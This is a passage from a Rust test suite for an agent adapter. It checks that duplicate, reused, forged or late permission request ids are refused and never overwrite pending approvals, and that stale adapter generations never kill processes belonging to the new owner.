// ---- round 3 review: pending registration and reply binding (B2) ------------------------

#[tokio::test]
async fn hermes_duplicate_server_request_id_is_refused_and_never_overwrites() {
    // B2: an upstream request repeating an id that is already pending is
    // refused with -32601; the first request stays pending and replyable,
    // exactly one permission is surfaced, and only the decision for the
    // original ever reaches the agent.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission_duplicate", "permission": {"kind": "edit", "path": "out.txt"}}}),
        false,
    );
    let adapter = launch(&fixture, "duplicate-id", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    // The fake sends both requests back to back; the duplicate is refused as
    // soon as the adapter reads it (while events are polled), before any
    // decision exists.
    let pumped = pump(&mut turn, Duration::from_millis(500))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    assert!(
        pumped
            .iter()
            .all(|event| !matches!(event, AdapterEvent::PermissionAsked(_))),
        "the duplicate is never surfaced: {pumped:?}"
    );
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1, "the duplicate gets exactly one reply");
    assert_eq!(
        replies[0]["reply"]["error"]["code"],
        json!(-32601),
        "the duplicate is refused before any decision exists"
    );
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("duplicate_server_request_id")
    );
    // The original is intact: still pending with its own id and replyable.
    let got = adapter
        .get_permission(&session_id, &asked.id)
        .await
        .unwrap();
    assert_eq!(got.id, asked.id);
    assert!(is_opaque_public_id(&asked.id, "hermes-perm"));
    adapter
        .reply_permission(&session_id, &asked.id, PermissionDecision::Once, None)
        .await
        .unwrap();
    assert!(matches!(
        adapter
            .reply_permission(&session_id, &asked.id, PermissionDecision::Once, None)
            .await,
        Err(AdapterError::InteractionNotPending)
    ));
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        !rest
            .iter()
            .any(|event| matches!(event, AdapterEvent::PermissionAsked(_))),
        "the duplicate is never surfaced"
    );
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. }))
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 2, "one refusal and one decision");
    let refusals: Vec<&Value> = replies
        .iter()
        .copied()
        .filter(|entry| entry["reply"].get("error").is_some())
        .collect();
    let decisions: Vec<&Value> = replies
        .iter()
        .copied()
        .filter(|entry| entry["reply"].get("result").is_some())
        .collect();
    assert_eq!(refusals.len(), 1);
    assert_eq!(refusals[0]["reply"]["error"]["code"], json!(-32601));
    assert_eq!(decisions.len(), 1);
    assert_eq!(
        decisions[0]["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "allow_once"}})
    );
    assert_eq!(
        std::fs::read_to_string(&fixture.marker_path).unwrap(),
        "written",
        "exactly the allowed decision has its side effect"
    );
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_duplicate_minus_32601_refusal_never_extends_the_existing_deadline() {
    // S3/B2: an unknown request starts the 1s `-32601` bound; a later
    // permission request reusing an id that is already pending is refused
    // with `-32601` as a duplicate. That refusal must keep the existing
    // deadline (`min`), never reset/extend it to a fresh full window.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission_then_unknown_then_duplicate",
            "permission": {"wire_id": 9001, "kind": "edit", "path": "out.txt"},
            "unknown_delay": 0.05, "duplicate_delay": 0.5}}),
        false,
    );
    let adapter = launch(
        &fixture,
        "duplicate-deadline",
        launch_options(Some(Duration::from_secs(1)), None),
    )
    .await
    .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let first = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    assert_eq!(
        first
            .iter()
            .filter(|event| matches!(event, AdapterEvent::PermissionAsked(_)))
            .count(),
        1
    );
    let started = Instant::now();
    // The duplicate arrives within the 1s window; no second approval may be
    // surfaced while the first stays pending.
    let pumped = pump(&mut turn, Duration::from_millis(750))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    assert!(
        !pumped
            .iter()
            .any(|event| matches!(event, AdapterEvent::PermissionAsked(_))),
        "duplicate request must not surface an event: {pumped:?}"
    );
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("duplicate_server_request_id"),
        "the reused id was refused as a duplicate"
    );
    collect_rest(&mut turn)
        .await
        .expect_err("the original bounded wait must end the turn");
    let elapsed = started.elapsed();
    assert!(
        elapsed >= Duration::from_millis(950) && elapsed < Duration::from_millis(1400),
        "the duplicate refusal extended the -32601 deadline: {elapsed:?}"
    );
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Incomplete { reason }) if reason == "permission_timeout_after_minus_32601"
    ));
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("permission_timeout_after_minus_32601")
    );
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 2, "unknown + duplicate refusals only");
    for reply in &replies {
        assert_eq!(
            reply["reply"]["error"]["code"],
            json!(-32601),
            "only -32601 refusals were written"
        );
        assert!(reply["reply"].get("result").is_none());
    }
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_reused_wire_id_after_reply_is_refused_with_zero_new_events() {
    // B2: after the first request with wire id 9001 was answered (and left
    // `pending`), the upstream reuses the same wire id in the same turn. It
    // has the same public id, so registration must be refused with `-32601`
    // (duplicate), with no second permission/form event and no overwrite.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission_reuse_after_reply",
            "permission": {"wire_id": 9001, "kind": "edit", "path": "out.txt"}}}),
        false,
    );
    let adapter = launch(&fixture, "reuse-id", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let first = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&first);
    adapter
        .reply_permission(&session_id, &asked.id, PermissionDecision::Once, None)
        .await
        .unwrap();
    let rest = collect_rest(&mut turn).await.unwrap();
    let asked_count = first
        .iter()
        .chain(rest.iter())
        .filter(|event| matches!(event, AdapterEvent::PermissionAsked(_)))
        .count();
    assert_eq!(asked_count, 1, "reused id must not surface a second event");
    assert!(
        !rest
            .iter()
            .any(|event| matches!(event, AdapterEvent::FormCreated(_))),
        "no second form event: {rest:?}"
    );
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. })),
        "the first decision's tool result still arrives: {rest:?}"
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("duplicate_server_request_id")
    );
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 2);
    assert_eq!(
        replies[0]["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "allow_once"}})
    );
    assert_eq!(replies[1]["reply"]["error"]["code"], json!(-32601));
    assert!(replies[1]["reply"].get("result").is_none());
    assert_eq!(
        std::fs::read_to_string(&fixture.marker_path).unwrap(),
        "written"
    );
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_cross_type_wire_id_reuse_with_number_is_refused_and_new_turn_can_reuse_it() {
    // B6: the same numeric raw wire id is used first by a real permission and
    // then by an elicitation/create in the same turn. Each interaction type
    // has a different public-id prefix, so the per-turn set must track the
    // normalised raw wire id, not the public id.
    assert_cross_type_wire_id_reuse_refused(&json!(424242)).await;
}

#[tokio::test]
async fn hermes_cross_type_wire_id_reuse_with_string_is_refused_and_new_turn_can_reuse_it() {
    // B6: the same string raw wire id is likewise refused across types.
    assert_cross_type_wire_id_reuse_refused(&json!("424242")).await;
}

async fn assert_cross_type_wire_id_reuse_refused(wire_id: &Value) {
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [
                {
                    "behavior": "permission_then_cross_type_duplicate",
                    "permission": {"wire_id": wire_id, "kind": "edit", "path": "out.txt"}
                },
                {
                    "behavior": "permission",
                    "permission": {"wire_id": wire_id, "kind": "edit", "path": "out.txt"}
                }
            ]
        }),
        true,
    );
    let adapter = launch(
        &fixture,
        "cross-type-reuse",
        launch_options(None, Some(true)),
    )
    .await
    .unwrap();
    assert_eq!(adapter.question_mode(), QuestionMode::ElicitationForm);
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let asked = permission_asked(&events);
    let first_id = asked.id.clone();
    assert!(is_opaque_public_id(&first_id, "hermes-perm"));
    // Process the second (elicitation) request while the permission stays
    // pending: it must be refused fail-closed with no event.
    let pumped = pump(&mut turn, Duration::from_millis(500))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    assert!(
        pumped.iter().all(|event| !matches!(
            event,
            AdapterEvent::PermissionAsked(_) | AdapterEvent::FormCreated(_)
        )),
        "cross-type reuse must not surface an event: {pumped:?}"
    );
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("duplicate_server_request_id")
    );
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(
        replies.len(),
        1,
        "only the refused second request was answered on the wire"
    );
    assert_eq!(replies[0]["reply"]["id"], *wire_id);
    assert_eq!(replies[0]["reply"]["error"]["code"], json!(-32601));
    assert!(replies[0]["reply"].get("result").is_none());
    // The original permission is still pending and replyable exactly once.
    let got = adapter
        .get_permission(&session_id, &first_id)
        .await
        .unwrap();
    assert_eq!(got.id, first_id);
    adapter
        .reply_permission(&session_id, &first_id, PermissionDecision::Once, None)
        .await
        .unwrap();
    assert!(matches!(
        adapter
            .reply_permission(&session_id, &first_id, PermissionDecision::Once, None)
            .await,
        Err(AdapterError::InteractionNotPending)
    ));
    assert!(matches!(
        adapter.get_permission(&session_id, &first_id).await,
        Err(AdapterError::InteractionNotPending)
    ));
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        rest.iter().all(|event| !matches!(
            event,
            AdapterEvent::PermissionAsked(_) | AdapterEvent::FormCreated(_)
        )),
        "cross-type reuse never surfaces a second event: {rest:?}"
    );
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. }))
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 2, "one -32601 refusal and one decision");
    let refusals: Vec<&Value> = replies
        .iter()
        .copied()
        .filter(|entry| entry["reply"].get("error").is_some())
        .collect();
    let decisions: Vec<&Value> = replies
        .iter()
        .copied()
        .filter(|entry| entry["reply"].get("result").is_some())
        .collect();
    assert_eq!(refusals.len(), 1);
    assert_eq!(refusals[0]["reply"]["error"]["code"], json!(-32601));
    assert_eq!(decisions.len(), 1);
    assert_eq!(decisions[0]["reply"]["id"], *wire_id);
    assert_eq!(
        decisions[0]["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "allow_once"}})
    );
    assert_eq!(
        std::fs::read_to_string(&fixture.marker_path).unwrap(),
        "written"
    );

    // The per-turn set is cleared when the turn ends: a new turn may reuse
    // the same raw wire id and gets its own decision on the wire.
    let mut next = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt again"))
        .await
        .unwrap();
    let events = collect_until(
        &mut next,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    assert_eq!(
        events
            .iter()
            .filter(|event| matches!(event, AdapterEvent::PermissionAsked(_)))
            .count(),
        1
    );
    let asked = permission_asked(&events);
    assert!(is_opaque_public_id(&asked.id, "hermes-perm"));
    assert_ne!(asked.id, first_id);
    adapter
        .reply_permission(&session_id, &asked.id, PermissionDecision::Reject, None)
        .await
        .unwrap();
    let rest = collect_rest(&mut next).await.unwrap();
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolFailed { .. }))
    );
    assert_eq!(next.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 3);
    assert_eq!(replies[2]["reply"]["id"], *wire_id);
    assert_eq!(
        replies[2]["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "deny"}})
    );
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_number_and_string_wire_ids_are_distinct_in_the_same_turn() {
    // Normalisation is type-tagged: JSON number `1` and JSON string `"1"` are
    // different raw wire ids and both register in one turn, each answered on
    // its own typed wire id.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "typed_wire_ids_distinct",
            "permission": {"kind": "edit", "path": "out.txt"}}}),
        true,
    );
    let adapter = launch(&fixture, "typed-ids", launch_options(None, Some(true)))
        .await
        .unwrap();
    assert_eq!(adapter.question_mode(), QuestionMode::ElicitationForm);
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::FormCreated(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    assert_eq!(
        events
            .iter()
            .filter(|event| matches!(event, AdapterEvent::PermissionAsked(_)))
            .count(),
        1
    );
    let asked = permission_asked(&events);
    let form = form_created(&events);
    assert!(is_opaque_public_id(&asked.id, "hermes-perm"));
    assert!(is_opaque_public_id(&form.id, "hermes-q"));
    assert_ne!(asked.id, form.id);
    assert_eq!(
        adapter
            .get_permission(&session_id, &asked.id)
            .await
            .unwrap()
            .id,
        asked.id
    );
    let value = form.fields[0].options[1].value.clone();
    adapter
        .reply_permission(&session_id, &asked.id, PermissionDecision::Once, None)
        .await
        .unwrap();
    assert!(matches!(
        adapter.get_form(&session_id, &form.id).await.unwrap().state,
        FormState::Pending
    ));
    adapter
        .reply_form(&session_id, &form.id, answer(&value))
        .await
        .unwrap();
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        rest.iter()
            .any(|event| matches!(event, AdapterEvent::ToolSuccess { .. }))
    );
    assert_eq!(turn.terminal(), Some(&TurnStatus::Succeeded));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 2, "both typed ids were answered");
    let numeric = replies
        .iter()
        .copied()
        .find(|entry| entry["reply"]["id"] == json!(1))
        .expect("numeric id reply");
    let string = replies
        .iter()
        .copied()
        .find(|entry| entry["reply"]["id"] == json!("1"))
        .expect("string id reply");
    assert_eq!(
        numeric["reply"]["result"],
        json!({"outcome": {"outcome": "selected", "optionId": "allow_once"}})
    );
    assert_eq!(
        string["reply"]["result"],
        json!({"action": "accept", "content": {"answer": "blue"}})
    );
    assert_eq!(
        std::fs::read_to_string(&fixture.marker_path).unwrap(),
        "written"
    );
    adapter.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_late_server_request_after_cancel_is_refused_without_registration() {
    // B2: a server request that arrives after the user stopped the turn is
    // refused fail-closed, never registered (no public event, nothing
    // replyable) and the stop still ends the turn as `Interrupted`.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission_after_cancel", "permission": {"kind": "edit", "path": "out.txt"}}}),
        false,
    );
    let adapter = launch(&fixture, "late-request", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
        .await
        .unwrap();
    collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let handle = turn.turn_handle().clone();
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(
        !rest
            .iter()
            .any(|event| matches!(event, AdapterEvent::PermissionAsked(_))),
        "a late request is never surfaced: {rest:?}"
    );
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Interrupted { reason }) if reason == "user"
    ));
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 1, "the late request gets exactly one reply");
    assert_eq!(replies[0]["late_after_cancel"], json!(true));
    assert_eq!(replies[0]["reply"]["error"]["code"], json!(-32601));
    assert!(
        replies
            .iter()
            .all(|reply| reply["reply"].get("result").is_none()),
        "no decision may be written after the stop"
    );
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("server_request_after_cancel")
    );
    assert!(!fixture.marker_path.exists());
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_reply_binding_is_verified_before_any_wire_write() {
    // B2: a reply only ever reaches the *registered* wire request. Public ids
    // are bound to (session, turn, wire id): the same wire id in another turn
    // yields another public id, and stale, forged, legacy or foreign-session
    // ids fail with nothing written to the wire.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [
            {"behavior": "permission", "permission": {"kind": "edit", "path": "out.txt"}},
            {"behavior": "permission", "permission": {"kind": "edit", "path": "out.txt"}},
            {"behavior": "text"}
        ]}),
        false,
    );
    let adapter = launch(&fixture, "binding", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "one"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let first = permission_asked(&events);
    adapter
        .reply_permission(&session_id, &first.id, PermissionDecision::Once, None)
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();

    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "two"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::PermissionAsked(_)),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let second = permission_asked(&events);
    // Same upstream wire id (9001), different turn: distinct public ids, so
    // neither registration could overwrite the other.
    assert_ne!(first.id, second.id);
    assert!(is_opaque_public_id(&second.id, "hermes-perm"));
    for forged in [
        first.id.clone(),
        "9001".to_owned(),
        "hermes-perm-9001".to_owned(),
        "hermes-perm-0123456789abcdef".to_owned(),
    ] {
        assert!(
            matches!(
                adapter
                    .reply_permission(&session_id, &forged, PermissionDecision::Once, None)
                    .await,
                Err(AdapterError::InteractionNotPending)
            ),
            "{forged} must not be replyable"
        );
        assert!(matches!(
            adapter.get_permission(&session_id, &forged).await,
            Err(AdapterError::InteractionNotPending)
        ));
    }
    assert!(matches!(
        adapter
            .reply_permission("other-session", &second.id, PermissionDecision::Once, None)
            .await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    // Nothing was claimed or written by the refused attempts.
    adapter
        .get_permission(&session_id, &second.id)
        .await
        .unwrap();
    assert_eq!(
        server_request_replies(&read_log(&fixture.log_path)).len(),
        1
    );
    adapter
        .reply_permission(&session_id, &second.id, PermissionDecision::Reject, None)
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let log = read_log(&fixture.log_path);
    let replies = server_request_replies(&log);
    assert_eq!(replies.len(), 2, "one decision per registered request");
    assert_eq!(
        replies[0]["reply"]["result"]["outcome"]["optionId"],
        json!("allow_once")
    );
    assert_eq!(
        replies[1]["reply"]["result"]["outcome"]["optionId"],
        json!("deny")
    );
    adapter.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_cancel_racing_a_late_permission_never_decides_on_the_wire() {
    // B2: the user's stop and an incoming permission race. Whatever the
    // interleaving — request registered then swept, or refused as late — no
    // decision reaches the wire, nothing stays replyable and no side effect
    // happens.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "permission", "permission": {"kind": "edit", "path": "out.txt"}}}),
        false,
    );
    for attempt in 0..12 {
        let adapter = launch(
            &fixture,
            &format!("race-{attempt}"),
            launch_options(None, None),
        )
        .await
        .unwrap();
        let session_id = adapter
            .create_session(create_request(&fixture, None))
            .await
            .unwrap()
            .info
            .id;
        let mut turn = adapter
            .open_turn(&session_id, turn_request(&fixture, "write out.txt"))
            .await
            .unwrap();
        let handle = turn.turn_handle().clone();
        let (interrupted, events) = tokio::join!(
            adapter.interrupt(&session_id, &handle),
            collect_until(
                &mut turn,
                |event| matches!(event, AdapterEvent::PermissionAsked(_)),
                Duration::from_secs(20),
            )
        );
        assert!(interrupted.unwrap(), "the turn is active when stopped");
        let events = events.unwrap_or_else(|error| panic!("{error}"));
        if let Some(asked) = events.iter().find_map(|event| match event {
            AdapterEvent::PermissionAsked(request) => Some(request.clone()),
            _ => None,
        }) {
            // Registered before the stop swept it: no longer replyable.
            assert!(matches!(
                adapter
                    .reply_permission(&session_id, &asked.id, PermissionDecision::Once, None)
                    .await,
                Err(AdapterError::InteractionNotPending)
            ));
        }
        let rest = collect_rest(&mut turn).await.unwrap();
        assert!(
            !rest
                .iter()
                .any(|event| matches!(event, AdapterEvent::PermissionAsked(_)))
        );
        assert!(turn.terminal().is_some());
        let log = read_log(&fixture.log_path);
        assert!(
            server_request_replies(&log)
                .iter()
                .all(|reply| reply["reply"].get("result").is_none()),
            "attempt {attempt}: a decision reached the wire after the stop"
        );
        assert!(
            !fixture.marker_path.exists(),
            "attempt {attempt}: side effect after the stop"
        );
        adapter.shutdown().await;
    }
}

// ---- round 3 review: home ownership generations (B3) -------------------------------------

/// Wait until at least `min` processes carry the home's `HERMES_HOME` (the
/// fake announces the tool call before it spawns the tool child).
async fn wait_home_processes(home: &Path, min: usize, timeout: Duration) -> Vec<u32> {
    let deadline = Instant::now() + timeout;
    loop {
        let pids = find_hermes_home_processes(home);
        if pids.len() >= min {
            return pids;
        }
        assert!(
            Instant::now() < deadline,
            "expected at least {min} processes in the home, found {pids:?}"
        );
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
}

async fn wait_home_empty(home: &Path, timeout: Duration) -> bool {
    let deadline = Instant::now() + timeout;
    loop {
        if find_hermes_home_processes(home).is_empty() {
            return true;
        }
        if Instant::now() >= deadline {
            return false;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_stale_adapter_drop_never_kills_the_new_generation_on_the_same_home() {
    // B3/BL-1: session homes are deterministic per session id, so a new
    // adapter generation reuses the home of the generation it replaces. The
    // old generation carries a child that ignores SIGTERM (so its home cleanup
    // stays in the bounded grace wait); the new generation starts either
    // before the old drop or while the old cleanup is already waiting. Only
    // the current owner may sweep the home: the new agent and its tool child
    // stay alive and receive no signal (recorded by their SIGTERM handlers,
    // and SIGKILL would kill them), ownership stays with the new generation,
    // and the new owner's shutdown cleans the home to zero.
    for new_generation_runs_first in [true, false] {
        let fixture = make_fixture(&json!({}), false);
        // Model a concurrent child retaining a writable handle to the script.
        let _writer = std::fs::OpenOptions::new()
            .write(true)
            .open(&fixture.script)
            .unwrap();
        let old_child_signals = fixture.root.join("old-child-signals.txt");
        let new_agent_signals = fixture.root.join("new-agent-signals.txt");
        let new_child_signals = fixture.root.join("new-child-signals.txt");
        let old_scenario = json!({"prompt_scripts": [
            {"behavior": "tool_wait_cancel", "tool": {
                "id": "native-tool", "spawn": "sleep 120", "ignore_sigterm": true,
                "signal_log": old_child_signals.to_string_lossy(),
                "pids_path": fixture.pids_path, "kill_on_cancel": true}},
            {"behavior": "text", "chunks": ["done"]}
        ]});
        write_scenario(&fixture, &old_scenario);
        let old = launch(&fixture, "same-home", launch_options(None, None))
            .await
            .unwrap();
        let old_session = old
            .create_session(create_request(&fixture, None))
            .await
            .unwrap()
            .info
            .id;
        let mut old_turn = old
            .open_turn(&old_session, turn_request(&fixture, "old"))
            .await
            .unwrap();
        collect_until(
            &mut old_turn,
            |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
            Duration::from_secs(20),
        )
        .await
        .unwrap_or_else(|error| panic!("{error}"));
        let old_child_pids: Vec<u32> = wait_for_file(&fixture.pids_path, Duration::from_secs(5))
            .await
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|pid| pid.as_u64())
            .map(|pid| pid as u32)
            .collect();
        assert_eq!(old_child_pids.len(), 1);
        let old_child = old_child_pids[0];
        let home = find_hermes_home(&fixture.root);
        let old_pids = wait_home_processes(&home, 2, Duration::from_secs(10)).await;
        assert!(
            old_pids.contains(&old_child),
            "old tool child is attributed to the home: {old_pids:?}"
        );
        let old_agent = old_pids
            .iter()
            .copied()
            .find(|pid| *pid != old_child)
            .expect("old agent process");
        let old_generation = home_owner_generation(&home).expect("old generation owns the home");

        // The new generation's own agent and tool child record SIGTERM into
        // separate files (and exit, so SIGKILL/TERM is also observable by
        // their death); non-sensitive `A:` labels are part of the normal text.
        let new_scenario = json!({
            "agent_signal_log": new_agent_signals.to_string_lossy(),
            "prompt_scripts": [
                {"behavior": "tool_wait_cancel", "tool": {
                    "id": "native-tool", "spawn": "sleep 120",
                    "signal_log": new_child_signals.to_string_lossy(),
                    "pids_path": fixture.pids_path, "kill_on_cancel": true}},
                {"behavior": "text", "chunks": ["done"]}
            ]
        });
        let new = if new_generation_runs_first {
            // New generation launches first: its takeover cleanup clears the
            // old generation (including the stubborn child) before its agent
            // is spawned; the old adapter is dropped late and must not sweep.
            write_scenario(&fixture, &new_scenario);
            let new = launch(&fixture, "same-home", launch_options(None, None))
                .await
                .unwrap();
            assert_ne!(
                home_owner_generation(&home),
                Some(old_generation),
                "the latest launch owns the home"
            );
            for pid in &old_pids {
                assert!(
                    wait_pid_dead(*pid, Duration::from_secs(10)).await,
                    "old process {pid} survived the takeover"
                );
            }
            drop(old);
            new
        } else {
            // Old adapter is dropped first; its cleanup signals the stubborn
            // child (which logs the term and keeps waiting), so wait until the
            // old cleanup is inside its grace wait, then launch the new
            // generation on the same home.
            drop(old);
            let deadline = Instant::now() + Duration::from_secs(5);
            loop {
                let signaled = std::fs::read(&old_child_signals)
                    .map(|bytes| !bytes.is_empty())
                    .unwrap_or(false);
                if signaled {
                    break;
                }
                assert!(
                    Instant::now() < deadline,
                    "old cleanup never signalled its stubborn child"
                );
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            assert!(
                pid_alive(old_child),
                "old stubborn child {old_child} is still in the bounded grace wait"
            );
            write_scenario(&fixture, &new_scenario);
            let new = launch(&fixture, "same-home", launch_options(None, None))
                .await
                .unwrap();
            for pid in &old_pids {
                assert!(
                    wait_pid_dead(*pid, Duration::from_secs(10)).await,
                    "old process {pid} survived the takeover"
                );
            }
            new
        };
        let new_session = new
            .create_session(create_request(&fixture, None))
            .await
            .unwrap()
            .info
            .id;
        let mut new_turn = new
            .open_turn(&new_session, turn_request(&fixture, "new"))
            .await
            .unwrap();
        collect_until(
            &mut new_turn,
            |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
            Duration::from_secs(20),
        )
        .await
        .unwrap_or_else(|error| panic!("{error}"));
        let new_child_pids: Vec<u32> = wait_for_file(&fixture.pids_path, Duration::from_secs(5))
            .await
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|pid| pid.as_u64())
            .map(|pid| pid as u32)
            .collect();
        assert_eq!(new_child_pids.len(), 1);
        let new_child = new_child_pids[0];
        assert_ne!(new_child, old_child);
        let new_pids: Vec<u32> = wait_home_processes(&home, 2, Duration::from_secs(10))
            .await
            .into_iter()
            .filter(|pid| !old_pids.contains(pid))
            .collect();
        assert!(new_pids.len() >= 2, "new agent and its tool child");
        assert!(
            new_pids.contains(&new_child),
            "new tool child is attributed to the home: {new_pids:?}"
        );
        let new_agent = new_pids
            .iter()
            .copied()
            .find(|pid| *pid != new_child)
            .expect("new agent process");
        assert_ne!(new_agent, old_agent);
        let new_generation = home_owner_generation(&home).expect("new generation owns the home");
        assert_ne!(new_generation, old_generation);
        // Give any stale teardown ample time to (wrongly) sweeps/signals.
        tokio::time::sleep(Duration::from_millis(750)).await;
        let _ = collect_rest(&mut old_turn).await;
        tokio::time::sleep(Duration::from_millis(250)).await;
        assert!(pid_alive(new_agent), "new generation agent was killed");
        assert!(pid_alive(new_child), "new generation tool child was killed");
        assert!(
            std::fs::read(&new_agent_signals)
                .map(|bytes| bytes.is_empty())
                .unwrap_or(false),
            "the new agent received a signal from the stale generation"
        );
        assert!(
            std::fs::read(&new_child_signals)
                .map(|bytes| bytes.is_empty())
                .unwrap_or(false),
            "the new tool child received a signal from the stale generation"
        );
        assert!(
            !std::fs::read(&old_child_signals)
